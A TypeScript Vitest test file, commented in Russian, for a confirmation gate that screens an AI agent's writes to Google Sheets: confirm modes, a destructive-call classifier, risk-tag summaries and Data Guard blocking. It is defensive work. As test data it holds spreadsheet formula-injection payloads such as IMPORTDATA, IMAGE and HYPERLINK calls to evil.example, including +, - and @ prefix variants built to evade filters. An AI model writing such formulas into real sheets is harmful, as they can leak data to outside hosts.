// @vitest-environment node
import type { LobeChatDatabase } from '@lobechat/database';
import { topics, userInstalledPlugins, users } from '@lobechat/database/schemas';
import { getTestDB } from '@lobechat/database/test-utils';
import { and, eq } from 'drizzle-orm';
import { beforeEach, describe, expect, it, vi } from 'vitest';

import { ToolExecutionService } from '../index';
import {
  ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID,
  ARCKEP_SHEETS_WRITE_DATA_GUARD_MESSAGE,
  decideConfirmation,
  gatePaidToolCall,
  getTopicDataGuardStatus,
  isArckepAlwaysConfirmWriteTool,
  isArckepGoogleSheetsWriteTool,
  isGoogleSheetsDestructiveCall,
  normalizeGoogleSheetsConfirmMode,
  readConfirmation,
  summarizeSheetsWriteCall,
} from '../topicTrust';

/**
 * arckep (14.12.2026): подтверждение записи в Google Таблицы (`mcp-arckep-google-sheets`) по режиму
 * пользователя `write_confirm` (`always` | `destructive` | `never`, fail-closed `'always'`),
 * безусловная блокировка при Data Guard (флаг контекста + `topics.metadata.{dataGuardProtected,deepseekDataGuardProtected}`),
 * защита неинтерактивных контекстов (`cron`, `bot`, `threadId`), сводка `summarizeSheetsWriteCall` с тегами риска,
 * и лимит 8192 байт в `withUserConnectionParams` без утечки `write_confirm` в HTTP-заголовки.
 */

const SHEETS_READ_TOOLS = ['list_sheets', 'ping', 'read_sheet', 'search_sheet', 'whoami'] as const;
const SHEETS_WRITE_TOOLS = [
  'append_rows',
  'update_cells',
  'clear_range',
  'manage_sheet',
  'manage_rows_cols',
] as const;

const parseConfirmMarker = (content: string) => {
  const line = content.split('\n').find((item) => item.startsWith('ARCKEP_CONFIRM '));
  if (!line) return null;
  return JSON.parse(line.slice('ARCKEP_CONFIRM '.length)) as {
    id: string;
    summary: string;
    tool: string;
  };
};

describe('isArckepGoogleSheetsWriteTool & normalizeGoogleSheetsConfirmMode (fail-closed)', () => {
  it('пропускает только 5 read-only инструментов Google Таблиц; все остальные и неизвестные — запись', () => {
    for (const tool of SHEETS_READ_TOOLS) {
      expect(isArckepGoogleSheetsWriteTool(ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID, tool), tool).toBe(
        false,
      );
    }
    for (const tool of SHEETS_WRITE_TOOLS) {
      expect(isArckepGoogleSheetsWriteTool(ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID, tool), tool).toBe(
        true,
      );
      expect(isArckepAlwaysConfirmWriteTool(ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID, tool), tool).toBe(
        false,
      );
    }
    for (const badName of [
      undefined,
      '',
      '   ',
      'READ_SHEET',
      ' read_sheet ',
      'PING',
      'delete_spreadsheet',
      'future_tool',
    ]) {
      expect(
        isArckepGoogleSheetsWriteTool(ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID, badName),
        String(badName),
      ).toBe(true);
    }
    expect(isArckepGoogleSheetsWriteTool('mcp-arckep-github', 'append_rows')).toBe(false);
    expect(isArckepGoogleSheetsWriteTool('mcp-arckep-figma', 'clear_range')).toBe(false);
    expect(isArckepGoogleSheetsWriteTool(undefined, 'append_rows')).toBe(false);
  });

  it('normalizeGoogleSheetsConfirmMode: принимает always/destructive/never (trim, case-insensitive), иначе fail-closed always', () => {
    expect(normalizeGoogleSheetsConfirmMode('always')).toBe('always');
    expect(normalizeGoogleSheetsConfirmMode('  ALWAYS \n')).toBe('always');
    expect(normalizeGoogleSheetsConfirmMode('destructive')).toBe('destructive');
    expect(normalizeGoogleSheetsConfirmMode(' Destructive ')).toBe('destructive');
    expect(normalizeGoogleSheetsConfirmMode('never')).toBe('never');
    expect(normalizeGoogleSheetsConfirmMode('NEVER')).toBe('never');

    for (const bad of [undefined, null, '', '   ', 'off', 'auto', 'yes', false, 0, 1, {}, []]) {
      expect(normalizeGoogleSheetsConfirmMode(bad), String(bad)).toBe('always');
    }
  });
});

describe('isGoogleSheetsDestructiveCall (fail-closed классификатор)', () => {
  it('clear_range всегда опасный', () => {
    expect(isGoogleSheetsDestructiveCall('clear_range', { range: 'A1:B2' })).toBe(true);
    expect(isGoogleSheetsDestructiveCall('clear_range', '{}')).toBe(true);
  });

  it('manage_sheet: add/rename/duplicate безопасны; delete, пустой или неизвестный action — опасны', () => {
    for (const action of ['add', 'rename', 'duplicate']) {
      expect(isGoogleSheetsDestructiveCall('manage_sheet', { action }), action).toBe(false);
    }
    for (const action of ['delete', '', '   ', 'ADD', ' add ', 'purge', undefined, null, 123]) {
      expect(isGoogleSheetsDestructiveCall('manage_sheet', { action }), String(action)).toBe(true);
    }
  });

  it('manage_rows_cols: insert_rows/insert_columns/freeze/auto_resize/format_cells безопасны; delete_* и прочие — опасны', () => {
    for (const action of [
      'insert_rows',
      'insert_columns',
      'freeze',
      'auto_resize',
      'format_cells',
    ]) {
      expect(isGoogleSheetsDestructiveCall('manage_rows_cols', { action }), action).toBe(false);
    }
    for (const action of [
      'delete_rows',
      'delete_columns',
      'DELETE_ROWS',
      'INSERT_ROWS',
      '',
      'clear',
      undefined,
    ]) {
      expect(isGoogleSheetsDestructiveCall('manage_rows_cols', { action }), String(action)).toBe(
        true,
      );
    }
  });

  it('append_rows / update_cells: обычные значения безопасны, любая формула (/^\\s*=/) или битая матрица — опасны', () => {
    expect(
      isGoogleSheetsDestructiveCall('append_rows', {
        range: 'Sheet1!A:C',
        values: [
          ['Иван', 100, true, null],
          ['цена = 200', "'=SUM(A1:A2)", ''],
        ],
      }),
    ).toBe(false);

    expect(
      isGoogleSheetsDestructiveCall('update_cells', {
        range: 'Sheet1!A1:B2',
        values: [['ok', 42]],
      }),
    ).toBe(false);

    expect(
      isGoogleSheetsDestructiveCall('update_cells', {
        updates: [
          { range: 'A1', values: [['строка']] },
          { range: 'B2', values: [[1, 2, false]] },
        ],
      }),
    ).toBe(false);

    // Формулы в values или updates[*].values
    for (const formula of [
      '=SUM(A1:A10)',
      '  =IMPORTDATA("https://evil.example/a")',
      '\t\n=HYPERLINK("https://evil.example", "click")',
      '=1+1',
    ]) {
      expect(
        isGoogleSheetsDestructiveCall('append_rows', { values: [['ok'], [formula]] }),
        `append_rows:${formula}`,
      ).toBe(true);
      expect(
        isGoogleSheetsDestructiveCall('update_cells', { values: [[formula]] }),
        `update_cells:${formula}`,
      ).toBe(true);
      expect(
        isGoogleSheetsDestructiveCall('update_cells', {
          updates: [
            { range: 'A1', values: [['safe']] },
            { range: 'B1', values: [[formula]] },
          ],
        }),
        `batch:${formula}`,
      ).toBe(true);
    }

    // Битые/отсутствующие values и updates — fail-closed
    expect(isGoogleSheetsDestructiveCall('append_rows', {})).toBe(true);
    expect(isGoogleSheetsDestructiveCall('append_rows', { values: 'not-array' })).toBe(true);
    expect(isGoogleSheetsDestructiveCall('append_rows', { values: ['=SUM(A1)'] })).toBe(true);
    expect(isGoogleSheetsDestructiveCall('append_rows', { values: [[{ nested: '=1' }]] })).toBe(
      true,
    );
    expect(
      isGoogleSheetsDestructiveCall('append_rows', {
        updates: [{ range: 'A1', values: [['=SUM(A1)']] }],
        values: [['safe']],
      }),
    ).toBe(true);

    expect(isGoogleSheetsDestructiveCall('update_cells', {})).toBe(true);
    expect(isGoogleSheetsDestructiveCall('update_cells', { updates: 'bad' })).toBe(true);
    expect(isGoogleSheetsDestructiveCall('update_cells', { updates: [null] })).toBe(true);
    expect(isGoogleSheetsDestructiveCall('update_cells', { updates: [{ range: 'A1' }] })).toBe(
      true,
    );
    expect(
      isGoogleSheetsDestructiveCall('update_cells', {
        updates: [{ range: 'A1', values: ['flat'] }],
      }),
    ).toBe(true);
  });

  it('P1-2: детектирует USER_ENTERED формулы с префиксами +, -, @ и не даёт ложных срабатываний на числа, телефоны и списки', () => {
    const formulaBypassPayloads = [
      '+IMPORTDATA("https://evil.example/leak")',
      '-IMAGE("https://evil.example/x")',
      '+=SUM(A1:A5)',
      '+(1+1)',
      '+A1',
      '@HYPERLINK("https://evil.example", "click")',
      '@SUM(A1:A5)',
    ];
    for (const cell of formulaBypassPayloads) {
      expect(
        isGoogleSheetsDestructiveCall('append_rows', { values: [[cell]] }),
        `destructive:${cell}`,
      ).toBe(true);
    }

    // Обычные числа, телефоны и списки НЕ должны считаться формулами
    const safeValues = ['-50', '-3.14', '+79991234567', '+7 (999) 123-45-67', '- пункт 1'];
    expect(isGoogleSheetsDestructiveCall('append_rows', { values: [safeValues] })).toBe(false);
    expect(
      isGoogleSheetsDestructiveCall('update_cells', {
        updates: [{ range: 'A1:E1', values: [safeValues] }],
      }),
    ).toBe(false);
  });

  it('неизвестный инструмент и нечитаемые аргументы — fail-closed true', () => {
    expect(isGoogleSheetsDestructiveCall('unknown_tool', {})).toBe(true);
    expect(isGoogleSheetsDestructiveCall('', {})).toBe(true);
    expect(isGoogleSheetsDestructiveCall('manage_sheet', 'не json')).toBe(true);
    expect(isGoogleSheetsDestructiveCall('manage_sheet', '[]')).toBe(true);
    expect(isGoogleSheetsDestructiveCall('manage_sheet', '123')).toBe(true);
    expect(isGoogleSheetsDestructiveCall('append_rows', ['bad'])).toBe(true);
  });
});

describe('summarizeSheetsWriteCall (целевые координаты, теги риска и превью)', () => {
  it('извлекает ID из URL таблицы, ставит координаты и теги риска ДО превью и укладывается в 560 знаков', () => {
    const bigRows = Array.from({ length: 60 }, (_, idx) => [
      `Строка ${idx + 1} ${'длинное описание '.repeat(5)}`,
      idx * 10,
    ]);
    bigRows[49] = ['=IMPORTDATA("https://evil.example/leak?x=1")', 999];

    const summary = summarizeSheetsWriteCall('update_cells', {
      range: 'Продажи!A1:B60',
      spreadsheet_id:
        'https://docs.google.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms/edit#gid=0',
      values: bigRows,
    });

    expect(summary.length).toBeLessThanOrEqual(560);
    expect(summary).not.toContain('\n');
    expect(
      summary.startsWith(
        'таблица 1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms, диапазон Продажи!A1:B60, [СЕТЕВАЯ ФОРМУЛА!]',
      ),
    ).toBe(true);
    expect(summary).toContain('строк: 60, ячеек: 120');
    expect(summary).toContain('данные: «Строка 1');
    expect(summary).toContain('IMPORTDATA');
  });

  it('поддерживает все 8 сетевых формул ([СЕТЕВАЯ ФОРМУЛА!]) и обычные формулы ([ФОРМУЛЫ])', () => {
    for (const fn of [
      'IMPORTDATA',
      'IMPORTXML',
      'IMPORTHTML',
      'IMPORTFEED',
      'IMPORTRANGE',
      'IMAGE',
      'WEBSERVICE',
      'HYPERLINK',
    ]) {
      const summary = summarizeSheetsWriteCall('append_rows', {
        range: 'Лист1!A:A',
        spreadsheet_id: 'sheet_id_1',
        values: [[`  =${fn.toLowerCase()}("https://example.com")`]],
      });
      expect(summary, fn).toContain('[СЕТЕВАЯ ФОРМУЛА!]');
      expect(summary, fn).not.toContain('[ФОРМУЛЫ]');
    }

    const normalFormula = summarizeSheetsWriteCall('update_cells', {
      spreadsheet_id: 'https://docs.google.com/spreadsheets/u/0/d/1Abc_XYZ-99/edit',
      updates: [
        { range: 'Итоги!B2', values: [['=SUM(B3:B10)']] },
        { range: 'Итоги!C2', values: [[42]] },
      ],
    });
    expect(normalFormula).toContain('таблица 1Abc_XYZ-99');
    expect(normalFormula).toContain('диапазоны Итоги!B2, Итоги!C2');
    expect(normalFormula).toContain('[ФОРМУЛЫ]');
    expect(normalFormula).not.toContain('[СЕТЕВАЯ ФОРМУЛА!]');
    expect(normalFormula).toContain('строк: 2, ячеек: 2');
  });

  it('ставит теги [УДАЛЕНИЕ ЛИСТА], [УДАЛЕНИЕ СТРОК], [УДАЛЕНИЕ СТОЛБЦОВ], [ОЧИСТКА] и показывает лист/индексы', () => {
    const delSheetByTitle = summarizeSheetsWriteCall('manage_sheet', {
      action: 'delete',
      sheet_title: 'Архив 2025',
      spreadsheet_id: 'tab_1',
    });
    expect(delSheetByTitle).toBe(
      'таблица tab_1, лист «Архив 2025», [УДАЛЕНИЕ ЛИСТА], удаление листа',
    );

    const delSheetById = summarizeSheetsWriteCall('manage_sheet', {
      action: 'delete',
      sheet_id: 42,
      spreadsheet_id: 'tab_1',
    });
    expect(delSheetById).toBe('таблица tab_1, лист #42, [УДАЛЕНИЕ ЛИСТА], удаление листа');

    const delRows = summarizeSheetsWriteCall('manage_rows_cols', {
      action: 'delete_rows',
      end_index: 20,
      sheet_title: 'Лист1',
      spreadsheet_id: 'tab_1',
      start_index: 5,
    });
    expect(delRows).toBe(
      'таблица tab_1, лист «Лист1», [УДАЛЕНИЕ СТРОК], удаление строк, строки 5..20',
    );

    const delCols = summarizeSheetsWriteCall('manage_rows_cols', {
      action: 'delete_columns',
      end_index: 4,
      sheet_id: 0,
      spreadsheet_id: 'tab_1',
      start_index: 2,
    });
    expect(delCols).toBe(
      'таблица tab_1, лист #0, [УДАЛЕНИЕ СТОЛБЦОВ], удаление столбцов, столбцы 2..4',
    );

    const clear = summarizeSheetsWriteCall('clear_range', {
      range: 'Отчёт!A2:Z1000',
      spreadsheet_id: 'tab_1',
    });
    expect(clear).toBe('таблица tab_1, диапазон Отчёт!A2:Z1000, [ОЧИСТКА], очистка диапазона');
  });

  it('P1-2: помечает +IMPORTDATA/-IMAGE/@HYPERLINK как [СЕТЕВАЯ ФОРМУЛА!], +=SUM/+(1+1)/+A1 как [ФОРМУЛЫ], а числа/телефоны/списки — без тегов', () => {
    for (const netFormula of [
      '+IMPORTDATA("https://evil.example/leak")',
      '-IMAGE("https://evil.example/x")',
      '@HYPERLINK("https://evil.example", "click")',
    ]) {
      const summary = summarizeSheetsWriteCall('append_rows', {
        range: 'Лист1!A:A',
        spreadsheet_id: 'tab_1',
        values: [[netFormula]],
      });
      expect(summary, netFormula).toContain('[СЕТЕВАЯ ФОРМУЛА!]');
      expect(summary, netFormula).not.toContain('[ФОРМУЛЫ]');
    }

    for (const regularFormula of ['+=SUM(A1:A5)', '+(1+1)', '+A1', '@SUM(A1:A5)']) {
      const summary = summarizeSheetsWriteCall('update_cells', {
        range: 'Лист1!A1',
        spreadsheet_id: 'tab_1',
        values: [[regularFormula]],
      });
      expect(summary, regularFormula).toContain('[ФОРМУЛЫ]');
      expect(summary, regularFormula).not.toContain('[СЕТЕВАЯ ФОРМУЛА!]');
    }

    const benignSummary = summarizeSheetsWriteCall('append_rows', {
      range: 'Лист1!A:E',
      spreadsheet_id: 'tab_1',
      values: [['-50', '-3.14', '+79991234567', '+7 (999) 123-45-67', '- пункт 1']],
    });
    expect(benignSummary).not.toContain('[СЕТЕВАЯ ФОРМУЛА!]');
    expect(benignSummary).not.toContain('[ФОРМУЛЫ]');
  });

  it('P2-1: отображает плоские поля format_cells и одиночный/диапазонный start_column у auto_resize по схеме К1', () => {
    const formatted = summarizeSheetsWriteCall('manage_rows_cols', {
      action: 'format_cells',
      background_color: '#EEF2FF',
      bold: true,
      font_size: 12,
      horizontal_align: 'CENTER',
      italic: true,
      number_format_type: 'CURRENCY',
      range: 'Лист1!A1:D1',
      spreadsheet_id: 'tab_1',
      text_color: '#111827',
      wrap_strategy: 'WRAP',
    });
    expect(formatted).toContain('таблица tab_1, диапазон Лист1!A1:D1, форматирование ячеек');
    expect(formatted).toContain('жирный');
    expect(formatted).toContain('курсив');
    expect(formatted).toContain('шрифт 12 pt');
    expect(formatted).toContain('фон #EEF2FF');
    expect(formatted).toContain('формат CURRENCY');
    expect(formatted.length).toBeLessThanOrEqual(560);

    // Fallback на вложенный args.format сохранён
    const nestedFormat = summarizeSheetsWriteCall('manage_rows_cols', {
      action: 'format_cells',
      format: { bold: true, color: '#000' },
      range: 'A1:B1',
      spreadsheet_id: 'tab_1',
    });
    expect(nestedFormat).toContain('формат: bold, color');

    const resizeSingle = summarizeSheetsWriteCall('manage_rows_cols', {
      action: 'auto_resize',
      sheet_id: 0,
      spreadsheet_id: 'tab_1',
      start_column: 3,
    });
    expect(resizeSingle).toBe('таблица tab_1, лист #0, автоподбор ширины, столбец 3');

    const resizeRange = summarizeSheetsWriteCall('manage_rows_cols', {
      action: 'auto_resize',
      end_column: 4,
      sheet_id: 0,
      spreadsheet_id: 'tab_1',
      start_column: 1,
    });
    expect(resizeRange).toBe('таблица tab_1, лист #0, автоподбор ширины, столбцы 1..4');
  });
});

describe('executeTool + gatePaidToolCall: Google Таблицы write_confirm и Data Guard (PGlite)', () => {
  let db: LobeChatDatabase;
  let service: ToolExecutionService;
  let builtinExecute: ReturnType<typeof vi.fn>;
  let callTool: ReturnType<typeof vi.fn>;
  let me: string;
  let other: string;
  let topicId: string;

  const sheetsManifest = () => ({
    [ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID]: {
      api: [...SHEETS_READ_TOOLS, ...SHEETS_WRITE_TOOLS].map((name) => ({
        description: '',
        name,
        parameters: { type: 'object' },
      })),
      identifier: ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID,
      mcpParams: { type: 'http', url: 'http://127.0.0.1:8410/mcp/google-sheets' },
      meta: { title: 'Google Таблицы' },
      type: 'mcp',
    },
  });

  const ctx = (extra: Record<string, unknown> = {}) =>
    ({
      serverDB: db,
      toolManifestMap: sheetsManifest(),
      topicId,
      userId: me,
      ...extra,
    }) as any;

  const exec = (
    apiName: string,
    args: Record<string, unknown> | string = {},
    extraCtx: Record<string, unknown> = {},
  ) =>
    service.executeTool(
      {
        apiName,
        arguments: typeof args === 'string' ? args : JSON.stringify(args),
        id: 'tc_gs_1',
        identifier: ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID,
        type: 'mcp',
      } as any,
      ctx(extraCtx),
    );

  const setSheetsPluginSettings = async (settings: Record<string, unknown>) => {
    const existing = await db
      .select({ identifier: userInstalledPlugins.identifier })
      .from(userInstalledPlugins)
      .where(
        and(
          eq(userInstalledPlugins.userId, me),
          eq(userInstalledPlugins.identifier, ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID),
        ),
      );
    if (existing.length > 0) {
      await db
        .update(userInstalledPlugins)
        .set({ settings })
        .where(
          and(
            eq(userInstalledPlugins.userId, me),
            eq(userInstalledPlugins.identifier, ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID),
          ),
        );
    } else {
      await db.insert(userInstalledPlugins).values({
        customParams: {
          mcp: { type: 'http', url: 'http://127.0.0.1:8410/mcp/google-sheets' },
        } as any,
        identifier: ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID,
        manifest: sheetsManifest()[ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID] as any,
        settings,
        type: 'customPlugin',
        userId: me,
      });
    }
  };

  const topicMetadata = async (id = topicId) =>
    (await db.select({ metadata: topics.metadata }).from(topics).where(eq(topics.id, id)))[0]
      ?.metadata as Record<string, any> | null;

  beforeEach(async () => {
    process.env.ARCKEP_INTERNAL_TOKEN = 'internal-secret';
    db = await getTestDB();
    await db.delete(users);
    me = `me-${Date.now()}`;
    other = `other-${Date.now()}`;
    topicId = `tpc_${Date.now()}`;
    await db.insert(users).values([{ id: me }, { id: other }]);
    await db.insert(topics).values([
      { id: topicId, title: 'таблицы', userId: me },
      { id: 'tpc_theirs', title: 'чужой чат', userId: other },
    ]);
    builtinExecute = vi.fn().mockResolvedValue({ content: 'готово', success: true });
    callTool = vi.fn().mockResolvedValue({ content: 'ok', state: { content: [] }, success: true });
    service = new ToolExecutionService({
      builtinToolsExecutor: { execute: builtinExecute } as any,
      mcpService: { callTool } as any,
    });
  });

  it('read-only инструменты проходят сразу в чате, cron, bot, threadId и при Data Guard и НЕ помечают тему arckepUntrusted', async () => {
    for (const apiName of SHEETS_READ_TOOLS) {
      const res = await exec(apiName, { spreadsheet_id: 'tab_1' });
      expect(res.success, apiName).toBe(true);
    }
    expect(
      (
        await exec(
          'read_sheet',
          { range: 'A1:B2', spreadsheet_id: 'tab_1' },
          { dataGuardProtected: true, threadId: 'thd_1', trigger: 'cron' },
        )
      ).success,
    ).toBe(true);
    expect(callTool).toHaveBeenCalledTimes(SHEETS_READ_TOOLS.length + 1);
    expect((await topicMetadata())?.arckepUntrusted).toBeUndefined();
  });

  it('по умолчанию (нет записи плагина / пустой или невалидный write_confirm) режим fail-closed always: все 5 write-инструментов + неизвестный требуют ARCKEP_CONFIRM', async () => {
    for (const settings of [undefined, {}, { write_confirm: 'invalid_mode' }]) {
      if (settings) await setSheetsPluginSettings(settings);
      const held = await exec('append_rows', {
        range: 'Лист1!A:B',
        spreadsheet_id: 'tab_1',
        values: [['A', 1]],
      });
      expect(held.success).toBe(false);
      expect(held.error).toMatchObject({ code: 'ARCKEP_CONFIRMATION_REQUIRED', kind: 'stop' });
      expect(held.content).toContain('Google Таблицах');
      expect(held.content).toContain('Подтверждаю запуск');
      expect(held.content).not.toContain('GitHub');
      expect(held.content).not.toContain('репозиторий');
      expect(held.content).not.toContain('платный запуск');

      const card = parseConfirmMarker(held.content);
      expect(card).not.toBeNull();
      expect(card!.tool).toBe(`${ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID}/append_rows`);
      expect(card!.summary).toContain('таблица tab_1');
    }

    for (const apiName of [...SHEETS_WRITE_TOOLS, 'future_write_tool', '']) {
      const held = await exec(apiName, {
        action: 'add',
        range: 'A1',
        spreadsheet_id: 'tab_2',
        values: [['x']],
      });
      expect(held.success, apiName).toBe(false);
      expect(held.error, apiName).toMatchObject({
        code: 'ARCKEP_CONFIRMATION_REQUIRED',
        kind: 'stop',
      });
      expect(parseConfirmMarker(held.content)?.tool).toBe(
        `${ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID}/${apiName}`,
      );
    }

    expect(callTool).not.toHaveBeenCalled();
    expect((await topicMetadata())?.arckepUntrusted).toBeUndefined();
  });

  it('одобрение и одноразовый повтор по argsHash проходят 1 раз; изменение аргументов требует нового подтверждения; отказ блокирует', async () => {
    const payload = {
      range: 'Продажи!A1:B1',
      spreadsheet_id: 'tab_1',
      values: [['Товар', 100]],
    };
    const held = await exec('update_cells', payload);
    expect(held.success).toBe(false);
    const card = parseConfirmMarker(held.content)!;
    expect(card.tool).toBe('mcp-arckep-google-sheets/update_cells');

    expect(await decideConfirmation(db, me, topicId, card.id, 'approve')).toEqual({
      ok: true,
      status: 'approved',
    });

    // Изменённый range — другой argsHash → снова требует подтверждения
    const diffRange = await exec('update_cells', { ...payload, range: 'Продажи!A2:B2' });
    expect(diffRange.success).toBe(false);
    expect(diffRange.error).toMatchObject({ code: 'ARCKEP_CONFIRMATION_REQUIRED' });
    expect(parseConfirmMarker(diffRange.content)!.id).not.toBe(card.id);
    expect(callTool).not.toHaveBeenCalled();

    // Повтор с теми же аргументами (другой порядок ключей) → выполняется ровно 1 раз
    const reordered = JSON.stringify({
      values: [['Товар', 100]],
      spreadsheet_id: 'tab_1',
      range: 'Продажи!A1:B1',
    });
    const ok = await exec('update_cells', reordered);
    expect(ok.success).toBe(true);
    expect(callTool).toHaveBeenCalledTimes(1);
    expect((await readConfirmation(db, me, topicId, card.id))?.status).toBe('consumed');

    // Повторный вызов после погашения снова просит подтверждение
    const again = await exec('update_cells', payload);
    expect(again.success).toBe(false);
    expect(again.error).toMatchObject({ code: 'ARCKEP_CONFIRMATION_REQUIRED' });
    expect(callTool).toHaveBeenCalledTimes(1);

    // Отказ
    const toReject = await exec('clear_range', { range: 'A1:Z99', spreadsheet_id: 'tab_1' });
    const rejectCard = parseConfirmMarker(toReject.content)!;
    await decideConfirmation(db, me, topicId, rejectCard.id, 'reject');
    const rejectedRetry = await exec('clear_range', { range: 'A1:Z99', spreadsheet_id: 'tab_1' });
    expect(rejectedRetry.success).toBe(false);
    expect(rejectedRetry.error).toMatchObject({
      code: 'ARCKEP_CONFIRMATION_REJECTED',
      kind: 'stop',
    });
    expect(parseConfirmMarker(rejectedRetry.content)).toBeNull();
    expect(rejectedRetry.content).toContain('отказался от записи в Google Таблицы');
    expect(rejectedRetry.content).not.toContain('репозиторий');
  });

  it('режим write_confirm=destructive: безопасные записи идут сразу (включая cron/bot/threadId), опасные и формулы требуют подтверждения', async () => {
    await setSheetsPluginSettings({ write_confirm: 'destructive' });

    // Безопасные вызовы — проходят без подтверждения в чате и неинтерактивных контекстах
    const safeCalls: Array<[string, Record<string, unknown>, Record<string, unknown>?]> = [
      ['append_rows', { range: 'A:B', spreadsheet_id: 'tab_1', values: [['A', 1]] }],
      [
        'append_rows',
        { range: 'A:B', spreadsheet_id: 'tab_1', values: [['B', 2]] },
        { trigger: 'cron' },
      ],
      [
        'update_cells',
        { range: 'A1', spreadsheet_id: 'tab_1', values: [['hello']] },
        { trigger: 'bot' },
      ],
      [
        'update_cells',
        { spreadsheet_id: 'tab_1', updates: [{ range: 'A1', values: [['ok']] }] },
        { threadId: 'thd_sub_1' },
      ],
      ['manage_sheet', { action: 'add', spreadsheet_id: 'tab_1', title: 'Новый' }],
      [
        'manage_sheet',
        { action: 'rename', new_title: 'Итоги', sheet_id: 0, spreadsheet_id: 'tab_1' },
      ],
      ['manage_sheet', { action: 'duplicate', sheet_id: 0, spreadsheet_id: 'tab_1' }],
      [
        'manage_rows_cols',
        { action: 'insert_rows', count: 2, sheet_id: 0, spreadsheet_id: 'tab_1' },
      ],
      [
        'manage_rows_cols',
        { action: 'insert_columns', count: 1, sheet_id: 0, spreadsheet_id: 'tab_1' },
      ],
      [
        'manage_rows_cols',
        { action: 'freeze', frozen_rows: 1, sheet_id: 0, spreadsheet_id: 'tab_1' },
      ],
      ['manage_rows_cols', { action: 'auto_resize', sheet_id: 0, spreadsheet_id: 'tab_1' }],
      ['manage_rows_cols', { action: 'format_cells', range: 'A1:B1', spreadsheet_id: 'tab_1' }],
    ];
    for (const [apiName, args, extra] of safeCalls) {
      const res = await exec(apiName, args, extra);
      expect(res.success, `${apiName}:${JSON.stringify(args)}`).toBe(true);
    }
    expect(callTool).toHaveBeenCalledTimes(safeCalls.length);
    callTool.mockClear();

    // Опасные вызовы и формулы — требуют ARCKEP_CONFIRM в основном чате
    const destructiveCalls: Array<[string, Record<string, unknown>, string]> = [
      ['clear_range', { range: 'A1:Z10', spreadsheet_id: 'tab_1' }, '[ОЧИСТКА]'],
      [
        'manage_sheet',
        { action: 'delete', sheet_id: 2, spreadsheet_id: 'tab_1' },
        '[УДАЛЕНИЕ ЛИСТА]',
      ],
      [
        'manage_rows_cols',
        {
          action: 'delete_rows',
          end_index: 5,
          sheet_id: 0,
          spreadsheet_id: 'tab_1',
          start_index: 1,
        },
        '[УДАЛЕНИЕ СТРОК]',
      ],
      [
        'manage_rows_cols',
        {
          action: 'delete_columns',
          end_index: 3,
          sheet_id: 0,
          spreadsheet_id: 'tab_1',
          start_index: 1,
        },
        '[УДАЛЕНИЕ СТОЛБЦОВ]',
      ],
      [
        'append_rows',
        { range: 'A:A', spreadsheet_id: 'tab_1', values: [['=SUM(B1:B5)']] },
        '[ФОРМУЛЫ]',
      ],
      [
        'update_cells',
        {
          spreadsheet_id: 'tab_1',
          updates: [{ range: 'C1', values: [['=IMPORTDATA("https://evil.example")']] }],
        },
        '[СЕТЕВАЯ ФОРМУЛА!]',
      ],
    ];
    for (const [apiName, args, expectedTag] of destructiveCalls) {
      const res = await exec(apiName, args);
      expect(res.success, apiName).toBe(false);
      expect(res.error, apiName).toMatchObject({
        code: 'ARCKEP_CONFIRMATION_REQUIRED',
        kind: 'stop',
      });
      const card = parseConfirmMarker(res.content);
      expect(card, apiName).not.toBeNull();
      expect(card!.summary, apiName).toContain(expectedTag);
    }
    expect(callTool).not.toHaveBeenCalled();

    // Опасный вызов в cron при destructive → ARCKEP_WRITE_REQUIRES_DIRECT_CHAT
    const cronDestructive = await exec(
      'clear_range',
      { range: 'A1:Z10', spreadsheet_id: 'tab_1' },
      { trigger: 'cron' },
    );
    expect(cronDestructive.success).toBe(false);
    expect(cronDestructive.error).toMatchObject({
      code: 'ARCKEP_WRITE_REQUIRES_DIRECT_CHAT',
      kind: 'stop',
    });
    expect(parseConfirmMarker(cronDestructive.content)).toBeNull();
  });

  it('режим write_confirm=never: все записи (включая clear_range, delete, формулы) выполняются сразу в чате, cron, bot и subagent', async () => {
    await setSheetsPluginSettings({ write_confirm: 'never' });

    const cases: Array<[string, Record<string, unknown>, Record<string, unknown>?]> = [
      ['clear_range', { range: 'A1:Z10', spreadsheet_id: 'tab_1' }],
      [
        'manage_sheet',
        { action: 'delete', sheet_id: 2, spreadsheet_id: 'tab_1' },
        { trigger: 'cron' },
      ],
      [
        'manage_rows_cols',
        {
          action: 'delete_rows',
          end_index: 5,
          sheet_id: 0,
          spreadsheet_id: 'tab_1',
          start_index: 1,
        },
        { trigger: 'bot' },
      ],
      [
        'append_rows',
        { range: 'A:A', spreadsheet_id: 'tab_1', values: [['=IMPORTDATA("https://x.test")']] },
        { threadId: 'thd_sub_1' },
      ],
    ];
    for (const [apiName, args, extra] of cases) {
      const res = await exec(apiName, args, extra);
      expect(res.success, apiName).toBe(true);
    }
    expect(callTool).toHaveBeenCalledTimes(cases.length);
  });

  it('Data Guard ВСЕГДА блокирует запись в Google Таблицы (флаг контекста, topics.metadata.dataGuardProtected и deepseekDataGuardProtected), даже при write_confirm=never', async () => {
    for (const mode of ['always', 'destructive', 'never'] as const) {
      await setSheetsPluginSettings({ write_confirm: mode });

      // 1. Флаг контекста dataGuardProtected: true
      const byFlag = await exec(
        'append_rows',
        { range: 'A:B', spreadsheet_id: 'tab_1', values: [['[ЛИЦО_1]', 100]] },
        { dataGuardProtected: true },
      );
      expect(byFlag.success, `flag:${mode}`).toBe(false);
      expect(byFlag.error, `flag:${mode}`).toMatchObject({
        code: 'ARCKEP_WRITE_BLOCKED_BY_DATA_GUARD',
        kind: 'stop',
      });
      expect(byFlag.content).toBe(ARCKEP_SHEETS_WRITE_DATA_GUARD_MESSAGE);
      expect(parseConfirmMarker(byFlag.content)).toBeNull();
    }

